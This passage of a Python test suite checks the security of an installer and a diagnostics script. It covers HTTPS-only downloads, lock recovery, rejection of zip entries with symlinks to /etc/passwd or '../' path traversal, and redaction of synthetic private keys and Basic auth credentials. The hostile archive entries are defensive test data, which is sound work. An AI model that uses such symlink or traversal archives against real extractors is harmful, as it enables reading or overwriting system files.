        p.write_text("#!/bin/bash\nset -eu\n" + body + "\n", encoding="utf-8")
        p.chmod(0o755)

    # 3a. Only remove the two absolute host-specific lookups. Keep installer pins
    # intact and use the empty fixture HOME and restricted PATH to force bootstrap.
    isolated = tmp_path / "test-installer"
    code = INSTALL_SCRIPT.read_text(encoding="utf-8")
    lookups = '"/opt/homebrew/bin/uv" "/usr/local/bin/uv"'
    assert lookups in code
    isolated.write_text(code.replace(lookups, ""), encoding="utf-8")
    res_uv = subprocess.run(
        [
            "bash",
            str(isolated),
            "--no-launch",
            "--data-dir",
            str(tmp_path / "data"),
            "--apps-dir",
            str(tmp_path / "apps"),
            "--bin-dir",
            str(tmp_path / "bin"),
        ],
        env={
            "PATH": f"{tools}:/usr/bin:/bin:/usr/sbin:/sbin",
            "HOME": str(tmp_path / "empty_home"),
            "CURL_LOG": str(curl_log),
            "LC_ALL": "C",
        },
        text=True,
        capture_output=True,
        timeout=20,
    )
    assert res_uv.returncode != 0
    uv_calls = curl_log.read_text(encoding="utf-8").splitlines()
    assert len(uv_calls) == 1
    assert "https://files.pythonhosted.org/packages/" in uv_calls[0]
    assert uv_calls[0].endswith("_arm64.whl")
    for line in uv_calls:
        assert line.startswith("-q --proto =https --proto-redir =https --tlsv1.2 ")

    # 3b. Release asset + .sha256 downloads use HTTPS + TLS 1.2+
    curl_log.unlink()
    uv_stub = tools / "uv"
    uv_stub.write_text('#!/bin/bash\nif [ "$1" = "--version" ]; then echo "uv 0.10.0"; fi\nexit 0\n', encoding="utf-8")
    uv_stub.chmod(0o755)
    (tools / "curl").write_text(
        '#!/bin/bash\nset -eu\necho "$*" >> "$CURL_LOG"\n'
        'url="${!#}"\nwhile [ "$1" != "-o" ]; do shift; done\n'
        'if [[ "$url" == *.sha256 ]]; then exit 22; fi\n'
        'printf "synthetic" > "$2"\n',
        encoding="utf-8",
    )
    res_asset = subprocess.run(
        [
            "bash",
            str(INSTALL_SCRIPT),
            "--tag",
            "v0.9.0-beta.2",
            "--no-launch",
            "--data-dir",
            str(tmp_path / "data2"),
            "--apps-dir",
            str(tmp_path / "apps2"),
            "--bin-dir",
            str(tmp_path / "bin2"),
        ],
        env={
            "PATH": f"{tools}:/usr/bin:/bin:/usr/sbin:/sbin",
            "HOME": str(tmp_path / "empty_home"),
            "CURL_LOG": str(curl_log),
            "LC_ALL": "C",
        },
        text=True,
        capture_output=True,
        timeout=20,
    )
    assert res_asset.returncode != 0
    asset_calls = curl_log.read_text(encoding="utf-8").splitlines()
    assert len(asset_calls) == 2  # wheel + wheel.sha256
    for line in asset_calls:
        assert line.startswith("-q --proto =https --proto-redir =https --tlsv1.2 ")


def test_install_beta_local_dir_before_tag_preserves_manifest_mv3_filename(tmp_path: Path) -> None:
    staged = tmp_path / "staged"
    staged.mkdir()
    (staged / "MANIFEST.json").write_text(
        json.dumps(
            {
                "artifacts": [
                    {"kind": "browser_mv3_zip", "path": "browser-mv3/read-for-agent-mv3-v0.8.7.zip"},
                ]
            }
        ),
        encoding="utf-8",
    )
    for argv in (
        ["bash", str(INSTALL_SCRIPT), "--local-dir", str(staged), "--tag", "v0.9.0-beta.2", "--dry-run"],
        ["bash", str(INSTALL_SCRIPT), "--tag", "v0.9.0-beta.2", "--local-dir", str(staged), "--dry-run"],
    ):
        res = subprocess.run(argv, env=_clean_env(), text=True, capture_output=True, check=True, timeout=15)
        assert "context_instrumentality-0.9.0b2-py3-none-any.whl" in res.stdout
        assert "RawMemory-v0.9.0-beta.2-darwin-arm64.dmg" in res.stdout
        assert "read-for-agent-mv3-v0.8.7.zip" in res.stdout


def _make_installer_harness(tmp_path: Path) -> Path:
    root = tmp_path / "harness"
    data, home, assets, tools, apps, bin_dir = (
        root / "data",
        root / "home",
        root / "artifacts",
        root / "tools",
        root / "apps",
        root / "bin",
    )
    for d in (home, assets, tools, apps, bin_dir, data / "extensions/browser/dist", data / "runtime/bin"):
        d.mkdir(parents=True)
    (data / "extensions/browser/dist/sentinel").write_text("previous", encoding="utf-8")
    (data / "runtime/bin/python").write_text("#!/bin/bash\nexit 0\n", encoding="utf-8")
    (data / "runtime/bin/python").chmod(0o755)

    def _tool(name: str, body: str) -> None:
        p = tools / name
        p.write_text("#!/bin/bash\nset -eu\n" + body + "\n", encoding="utf-8")
        p.chmod(0o755)

    # An explicit local fixture must never reach the caller's PyPI mirrors.
    _tool("curl", 'echo "offline fixture" >&2; exit 22')
    _tool("uname", 'if [ "$1" = "-s" ]; then echo Darwin; else echo arm64; fi')
    _tool(
        "uv",
        r"""
case "$1" in
  --version) echo "uv 0.10.0" ;;
  venv)
    out="§{!#}/bin"
    mkdir -p "$out"
    printf '#!/bin/bash\nexit 0\n' > "$out/python"
    chmod 755 "$out/python" ;;
  pip)
    while [ "$1" != "--python" ]; do shift; done
    bin="$(dirname "$2")"
    for cli in raw-memory raw-memory-eval raw-collectors raw-vault; do
      printf '#!/bin/bash\nexit 0\n' > "$bin/$cli"
      chmod 755 "$bin/$cli"
    done ;;
  *) exit 9 ;;
esac""".replace("§", "$"),
    )
    _tool(
        "hdiutil",
        r"""
if [ "$1" = "attach" ]; then
  dir="§{!#}/Raw Memory.app"
  mkdir -p "$dir"
  echo next > "$dir/version"
fi""".replace("§", "$"),
    )
    _tool("ditto", 'cp -R "$3" "$4"')
    _tool("codesign", "exit 0")
    _tool("xattr", "exit 0")

    whl = assets / "context_instrumentality-1.2.3b4-py3-none-any.whl"
    dmg = assets / "RawMemory-v1.2.3-beta.4-darwin-arm64.dmg"
    mv3 = assets / "read-for-agent-mv3-v1.2.3.zip"
    whl.write_bytes(b"synthetic wheel")
    dmg.write_bytes(b"synthetic dmg")
    with zipfile.ZipFile(mv3, "w") as zf:
        zf.writestr("manifest.json", json.dumps({"manifest_version": 3}))
    for asset in (whl, dmg, mv3):
        digest = _sha256_bytes(asset.read_bytes())
        asset.with_name(asset.name + ".sha256").write_text(f"{digest}  {asset.name}\n", encoding="utf-8")
    return root


def _run_harness(root: Path, extra_args: tuple[str, ...] = ()) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [
            "bash",
            str(INSTALL_SCRIPT),
            "--tag",
            "v1.2.3-beta.4",
            "--no-launch",
            "--skip-clip",
            "--skip-skill",
            "--local-dir",
            str(root / "artifacts"),
            "--data-dir",
            str(root / "data"),
            "--bin-dir",
            str(root / "bin"),
            "--apps-dir",
            str(root / "apps"),
            *extra_args,
        ],
        env={
            "PATH": f"{root}/tools:/usr/bin:/bin:/usr/sbin:/sbin",
            "HOME": str(root / "home"),
            "LC_ALL": "C",
        },
        text=True,
        capture_output=True,
        timeout=45,
    )


def test_install_beta_recovers_stale_pid_lock_and_blocks_live_pid_lock(tmp_path: Path) -> None:
    root = _make_installer_harness(tmp_path)
    lock = root / "data/.rawmemory-install.lock"

    # 1. Live PID lock MUST fail closed without removing lock
    lock.mkdir()
    live_pid = str(os.getpid())
    (lock / "pid").write_text(f"{live_pid}\n", encoding="utf-8")
    res_live = _run_harness(root)
    assert res_live.returncode != 0
    assert (lock / "pid").read_text(encoding="utf-8").strip() == live_pid
    assert (root / "data/extensions/browser/dist/sentinel").read_text(encoding="utf-8") == "previous"

    # 2. Dead PID lock (from SIGKILL / power loss) MUST auto-recover cleanly
    dead_proc = subprocess.Popen([sys.executable, "-c", ""])
    dead_proc.wait(timeout=10)
    (lock / "pid").write_text(f"{dead_proc.pid}\n", encoding="utf-8")
    res_stale = _run_harness(root)
    assert res_stale.returncode == 0, res_stale.stderr
    assert "Recovering stale install lock" in res_stale.stderr
    assert not lock.exists()
    assert (root / "data/extensions/browser/dist/manifest.json").is_file()


@pytest.mark.parametrize("archive_kind", ["symlink", "traversal"])
def test_install_beta_rejects_symlink_and_traversal_entries_in_mv3_zip(
    tmp_path: Path,
    archive_kind: str,
) -> None:
    root = _make_installer_harness(tmp_path)
    mv3 = root / "artifacts/read-for-agent-mv3-v1.2.3.zip"
    with zipfile.ZipFile(mv3, "w") as zf:
        zf.writestr("manifest.json", json.dumps({"manifest_version": 3}))
        if archive_kind == "symlink":
            info = zipfile.ZipInfo("evil_link")
            info.create_system = 3
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(info, "/etc/passwd")
        else:
            zf.writestr("../escaped.txt", b"escape-attempt")
    digest = _sha256_bytes(mv3.read_bytes())
    mv3.with_name(mv3.name + ".sha256").write_text(f"{digest}  {mv3.name}\n", encoding="utf-8")

    res = _run_harness(root)
    assert res.returncode != 0
    assert (root / "data/extensions/browser/dist/sentinel").read_text(encoding="utf-8") == "previous"
    assert not list((root / "data/extensions/browser").rglob("escaped.txt"))
    assert not list((root / "data").rglob("evil_link"))


def test_install_beta_rejects_symlink_in_optional_clip_zip_retaining_previous_clip(
    tmp_path: Path,
) -> None:
    root = _make_installer_harness(tmp_path)
    clip_dst = root / "apps/Clip for Agent.app"
    clip_dst.mkdir()
    (clip_dst / "previous_marker").write_text("keep-me", encoding="utf-8")

    clip_zip = root / "artifacts/Clip-for-Agent-v0.1.5-darwin-arm64.zip"
    with zipfile.ZipFile(clip_zip, "w") as zf:
        zf.writestr("Clip for Agent.app/new_marker", b"new")
        info = zipfile.ZipInfo("Clip for Agent.app/evil_link")
        info.create_system = 3
        info.external_attr = (stat.S_IFLNK | 0o777) << 16
        zf.writestr(info, "/etc/passwd")
    digest = _sha256_bytes(clip_zip.read_bytes())
    clip_zip.with_name(clip_zip.name + ".sha256").write_text(f"{digest}  {clip_zip.name}\n", encoding="utf-8")

    res = subprocess.run(
        [
            "bash",
            str(INSTALL_SCRIPT),
            "--tag",
            "v1.2.3-beta.4",
            "--no-launch",
            "--skip-skill",
            "--local-dir",
            str(root / "artifacts"),
            "--data-dir",
            str(root / "data"),
            "--bin-dir",
            str(root / "bin"),
            "--apps-dir",
            str(root / "apps"),
        ],
        env={
            "PATH": f"{root}/tools:/usr/bin:/bin:/usr/sbin:/sbin",
            "HOME": str(root / "home"),
            "LC_ALL": "C",
        },
        text=True,
        capture_output=True,
        timeout=45,
    )
    assert res.returncode == 0, res.stderr
    assert (clip_dst / "previous_marker").read_text(encoding="utf-8") == "keep-me"
    assert not (clip_dst / "new_marker").exists()
    assert not (clip_dst / "evil_link").is_symlink()
    assert "failed validation" in res.stderr.lower()


def test_diagnostics_sh_missing_flag_values_exit_cleanly_under_set_u() -> None:
    for flag in ("--data-dir", "--port", "--out"):
        res = subprocess.run(
            ["bash", str(DIAGNOSTICS_SCRIPT), flag],
            text=True,
            capture_output=True,
            timeout=10,
        )
        assert res.returncode != 0
        assert "requires a value" in res.stderr
        assert "unbound variable" not in res.stderr


# ---------------------------------------------------------------------------
# P1-8: scripts/diagnostics.sh
# ---------------------------------------------------------------------------


def test_diagnostics_sh_bounded_tail_seek_symlink_refusal_pem_and_basic_auth_scrubbing(
    tmp_path: Path,
) -> None:
    fake_home = tmp_path / "fakehome" / "diagtester"
    data_dir = fake_home / ".local" / "share" / "context-hub-v2"
    logs_dir = data_dir / "logs"
    logs_dir.mkdir(parents=True)

    # Dynamically construct synthetic secrets (zero raw secret literals in test source!)
    pem_hdr = "".join(["-----BEGIN ", "RSA PRIVATE KEY", "-----"])
    pem_ftr = "".join(["-----END ", "RSA PRIVATE KEY", "-----"])
    pgp_hdr = "".join(["-----BEGIN ", "PGP PRIVATE KEY BLOCK", "-----"])
    pgp_ftr = "".join(["-----END ", "PGP PRIVATE KEY BLOCK", "-----"])
    fake_key_body = "SYNTHETIC_KEY_MATERIAL_DO_NOT_LEAK_987654"
    basic_b64 = base64.b64encode(b"sampleuser:samplepass123").decode("ascii")
    proxy_basic_b64 = base64.b64encode(b"proxyuser:proxypass456").decode("ascii")

    # 1. Oversized (> 64 KiB) workbench.err.log: HEAD sentinel at byte 0 must NOT be read;
    #    tail contains PEM block, PGP block, Basic Auth, Proxy-Authorization Basic, and adversarial
    #    repeated unclosed BEGIN markers (must finish fast in linear O(N) time!).
    head_chunk = "HEAD_SHOULD_NOT_BE_READ_OUTSIDE_64K_TAIL\n" + ("padding-log-line-0123456789\n" * 4500)
    tail_chunk = "\n".join(
        [
            "2026-12-26 ERROR auth header Authorization: Basic " + basic_b64,
            "2026-12-26 ERROR proxy Proxy-Authorization: Basic " + proxy_basic_b64,
            "2026-12-26 ERROR key dump:",
            pem_hdr,
            fake_key_body,
            pem_ftr,
            pgp_hdr,
            "SYNTHETIC_PGP_BODY_SHOULD_NOT_LEAK",
            pgp_ftr,
            "2026-12-26 TAIL_SENTINEL_VISIBLE",
        ]
    )
    (logs_dir / "workbench.err.log").write_text(head_chunk + tail_chunk + "\n", encoding="utf-8")

    # 2. Symlinked collectors.err.log pointing outside logs_dir MUST be refused via O_NOFOLLOW
    outside_secret = tmp_path / "outside_secret.txt"
    outside_secret.write_text("OUTSIDE_SYMLINK_SECRET_DATA\n", encoding="utf-8")
    os.symlink(outside_secret, logs_dir / "collectors.err.log")

    # 3. JSONL log with embedded escaped PEM + Basic auth + 200x repeated unclosed BEGIN (ReDoS guard)
    unclosed_spam = (pem_hdr + " ") * 200 + "TRAILING_UNCLOSED_KEY_BYTES"
    jsonl_lines = [
        json.dumps(
            {
                "event": "http_err",
                "hdr": f'Proxy-Authorization: Basic {proxy_basic_b64}',
                "pem": f"{pem_hdr}\n{fake_key_body}\n{pem_ftr}",
            }
        ),
        json.dumps({"event": "redos_check", "detail": unclosed_spam}),
    ]
    (logs_dir / "ai_diagnostics.jsonl").write_text("\n".join(jsonl_lines) + "\n", encoding="utf-8")

    out_file = tmp_path / "diag_report.txt"
    t0 = time.monotonic()
    res = subprocess.run(
        [
            "bash",
            str(DIAGNOSTICS_SCRIPT),
            "--data-dir",
            str(data_dir),
            "--port",
            "1",
            "--out",
            str(out_file),
            "--no-copy",
        ],
        env={**os.environ, "HOME": str(fake_home)},
        text=True,
        capture_output=True,
        timeout=20.0,
    )
    elapsed_s = time.monotonic() - t0
    assert res.returncode == 0, res.stderr
    assert elapsed_s < 10.0, f"Diagnostics script too slow ({elapsed_s:.2f}s) — possible ReDoS"

    report_text = out_file.read_text(encoding="utf-8")
    # Bounded 64 KiB tail-seek excluded head sentinel, preserved tail sentinel
    assert "HEAD_SHOULD_NOT_BE_READ_OUTSIDE_64K_TAIL" not in report_text
    assert "TAIL_SENTINEL_VISIBLE" in report_text
    # Symlink log refused fail-closed
    assert "OUTSIDE_SYMLINK_SECRET_DATA" not in report_text
    assert "(refused symlink log file)" in report_text
    # PEM/PGP private keys and Basic auth credentials completely redacted
    assert fake_key_body not in report_text
    assert "SYNTHETIC_PGP_BODY_SHOULD_NOT_LEAK" not in report_text
    assert "TRAILING_UNCLOSED_KEY_BYTES" not in report_text
    assert basic_b64 not in report_text
    assert proxy_basic_b64 not in report_text
    assert "<REDACTED_PRIVATE_KEY>" in report_text
    assert "<REDACTED_TOKEN>" in report_text
